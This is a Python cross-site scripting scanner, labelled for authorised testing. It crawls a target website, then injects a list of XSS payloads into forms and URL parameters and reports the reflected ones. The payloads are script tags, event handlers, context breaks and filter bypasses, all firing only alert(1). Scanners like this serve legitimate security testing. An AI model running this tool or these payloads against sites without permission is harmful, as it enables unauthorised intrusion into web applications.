#!/usr/bin/env python3
"""
XSS Vulnerability Scanner - For Authorized Security Testing Only
Usage: python3 xss_scanner.py -u https://target.com [options]
"""

import requests
import argparse
import urllib.parse
import re
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urljoin, urlparse, parse_qs

# ========== CONFIG ==========
TIMEOUT = 10
THREADS = 10
USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
MAX_DEPTH = 2

# ========== PAYLOADS ==========
XSS_PAYLOADS = [
    # Basic
    "<script>alert(1)</script>",
    # Image event
    "<img src=x onerror=alert(1)>",
    # SVG
    "<svg onload=alert(1)>",
    # Body onload
    "<body onload=alert(1)>",
    # Input focus
    "<input autofocus onfocus=alert(1)>",
    # Details/on toggle
    "<details open ontoggle=alert(1)>",
    # Svg without tags
    "<svg/onload=alert(1)>",
    # HTML entities encoded variant
    "&#x3C;img src=x onerror=alert(1)&#x3E;",
    # JavaScript context break
    "';alert(1)//",
    # Attribute context break
    "\" onmouseover=alert(1) \"",
    # Polyglot
    "\"'><img src=x onerror=alert(1)>",
    # Iframe
    "<iframe onload=alert(1)>",
    # Meta
    "<meta http-equiv=\"refresh\" content=\"0;javascript:alert(1)\">",
    # Style based
    "<body style=\"animation-name:x\" onanimationstart=alert(1)>",
    "<style>@keyframes x{}</style><body style=\"animation-name:x\" onanimationend=alert(1)>",
    # Non-alphanumeric
    "<script>\\u0061lert(1)</script>",
    # Filter bypass with base
    "<<script>alert(1)</script>",
    # Unclosed
    "<script>alert(1)",
    # Encoded in src
    "<a href=\"javascript:alert(1)\">click</a>",
]

# ========== SCANNER ==========
class XSSScanner:
    def __init__(self, base_url, depth=MAX_DEPTH, cookies=None, headers=None):
        self.base_url = base_url.rstrip('/')
        self.max_depth = depth
        self.visited = set()
        self.forms = []
        self.vulnerable = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': USER_AGENT,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
        })
        if cookies:
            self.session.cookies.update(cookies)
        if headers:
            self.session.headers.update(headers)

    def crawl(self, url=None, depth=0):
        """Spider the target to discover pages and forms."""
        url = url or self.base_url
        if url in self.visited or depth > self.max_depth:
            return
        self.visited.add(url)

        try:
            resp = self.session.get(url, timeout=TIMEOUT)
            if 'text/html' not in resp.headers.get('Content-Type', ''):
                return

            soup = BeautifulSoup(resp.text, 'html.parser')

            # Collect forms
            for form in soup.find_all('form'):
                action = form.get('action')
                method = form.get('method', 'get').lower()
                form_url = urljoin(url, action) if action else url
                inputs = []
                for inp in form.find_all(['input', 'textarea', 'select']):
                    name = inp.get('name')
                    if name:
                        inputs.append({
                            'name': name,
                            'type': inp.get('type', 'text'),
                            'value': inp.get('value', '')
                        })
                self.forms.append({
                    'url': form_url,
                    'method': method,
                    'inputs': inputs
                })

            # Find links
            for link in soup.find_all('a', href=True):
                href = link['href']
                if href.startswith('#') or href.startswith('javascript:'):
                    continue
                full_url = urljoin(url, href)
                if full_url.startswith(self.base_url):
                    self.crawl(full_url, depth + 1)

        except Exception as e:
            print(f"[!] Error crawling {url}: {e}")

    def test_params(self, url, params, method='get'):
        """Test individual URL parameters."""
        for param in params:
            for payload in XSS_PAYLOADS:
                test_params = params.copy()
                test_params[param] = payload
                try:
                    if method == 'get':
                        resp = self.session.get(url, params=test_params, timeout=TIMEOUT)
                    else:
                        resp = self.session.post(url, data=test_params, timeout=TIMEOUT)

                    if payload.lower() in resp.text.lower():
                        encoded = urllib.parse.quote(payload)
                        if encoded.lower() in resp.text.lower() or payload in resp.text:
                            self.vulnerable.append({
                                'url': url,
                                'param': param,
                                'payload': payload,
                                'method': method.upper()
                            })
                            print(f"[+] XSS Found! {method.upper()} {url}?{param}={payload}")
                            # One finding per param is enough
                            return
                except Exception as e:
                    print(f"[!] Error testing {url}?{param}={payload}: {e}")

    def test_form(self, form):
        """Test a form with XSS payloads."""
        for payload in XSS_PAYLOADS:
            data = {}
            for inp in form['inputs']:
                if inp['type'] in ('text', 'search', 'textarea', 'hidden', ''):
                    data[inp['name']] = payload
                else:
                    data[inp['name']] = inp['value']

            try:
                if form['method'] == 'get':
                    resp = self.session.get(form['url'], params=data, timeout=TIMEOUT)
                else:
                    resp = self.session.post(form['url'], data=data, timeout=TIMEOUT)

                if payload.lower() in resp.text.lower():
                    self.vulnerable.append({
                        'url': form['url'],
                        'param': 'form_input',
                        'payload': payload,
                        'method': form['method'].upper()
                    })
                    print(f"[+] XSS in form! {form['method'].upper()} {form['url']} → {payload}")
                    return
            except Exception as e:
                print(f"[!] Error testing form {form['url']}: {e}")

    def test_url_params(self, soup, url):
        """Find and test query string parameters."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        # Also check for reflected params in the HTML
        for script in soup.find_all('script'):
            if script.string:
                for param in params:
                    for val in params[param]:
                        if val in script.string and len(val) > 3:
                            print(f"[*] Reflected param '{param}' appears in <script> context at {url}")
                            # Try script-context payloads
                            context_payloads = [
                                f"';alert(1)//",
                                f"\";alert(1)//",
                                f"</script><script>alert(1)</script>"
                            ]
                            for cp in context_payloads:
                                test_p = params.copy()
                                test_p[param] = [cp]
                                try:
                                    r = self.session.get(url, params=test_p, timeout=TIMEOUT)
                                    if cp in r.text:
                                        self.vulnerable.append({
                                            'url': url,
                                            'param': param,
                                            'payload': cp,
                                            'method': 'GET'
                                        })
                                        print(f"[+] Script context XSS! GET {url}?{param}={cp}")
                                        return
                                except:
                                    pass

        # Standard param testing
        for param in params:
            for payload in XSS_PAYLOADS[:3]:  # Quick test with top 3
                test_p = params.copy()
                test_p[param] = [payload]
                try:
                    r = self.session.get(url, params=test_p, timeout=TIMEOUT)
                    if payload in r.text:
                        self.vulnerable.append({
                            'url': url,
                            'param': param,
                            'payload': payload,
                            'method': 'GET'
                        })
                        print(f"[+] XSS Found! GET {url}?{param}={payload}")
                        return
                except:
                    pass

    def scan(self):
        """Run full scan."""
        print(f"[*] Crawling {self.base_url} (max depth: {self.max_depth})...")
        self.crawl()

        print(f"[*] Found {len(self.forms)} forms, {len(self.visited)} pages.")

        # Test forms
        print(f"[*] Testing {len(self.forms)} forms...")
        with ThreadPoolExecutor(max_workers=THREADS) as executor:
            futures = [executor.submit(self.test_form, form) for form in self.forms]
            for f in as_completed(futures):
                pass  # Results handled inside test_form

        # Test pages with query params
        print(f"[*] Testing {len(self.visited)} discovered pages...")
        for url in self.visited:
            if '?' in url:
                soup = BeautifulSoup(self.session.get(url, timeout=TIMEOUT).text, 'html.parser')
                self.test_url_params(soup, url)

        return self.vulnerable

    def report(self):
        """Print a summary report."""
        if not self.vulnerable:
            print("\n[✓] No XSS vulnerabilities found.")
            return

        print(f"\n{'='*60}")
        print(f"[!] {len(self.vulnerable)} XSS Vulnerabilities Found!")
        print(f"{'='*60}")
        for idx, vuln in enumerate(self.vulnerable, 1):
            print(f"\n--- Finding #{idx} ---")
            print(f"  URL:     {vuln['url']}")
            print(f"  Method:  {vuln['method']}")
            print(f"  Param:   {vuln['param']}")
            print(f"  Payload: {vuln['payload']}")
        print()


# ========== MAIN ==========
if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='XSS Scanner - Authorized Testing Only')
    parser.add_argument('-u', '--url', required=True, help='Target URL (e.g., https://example.com)')
    parser.add_argument('-d', '--depth', type=int, default=MAX_DEPTH, help='Crawl depth (default: 2)')
    parser.add_argument('-c', '--cookie', help='Session cookie (e.g., "PHPSESSID=abc123")')
    parser.add_argument('-t', '--threads', type=int, default=THREADS, help='Thread count (default: 10)')
    parser.add_argument('--header', action='append', help='Custom header (e.g., "Authorization: Bearer xyz")')
    args = parser.parse_args()

    cookies = {}
    if args.cookie:
        for part in args.cookie.split(';'):
            if '=' in part:
                k, v = part.strip().split('=', 1)
                cookies[k] = v

    headers = {}
    if args.header:
        for h in args.header:
            if ':' in h:
                k, v = h.split(':', 1)
                headers[k.strip()] = v.strip()

    scanner = XSSScanner(args.url, depth=args.depth, cookies=cookies, headers=headers)
    scanner.scan()
    scanner.report()
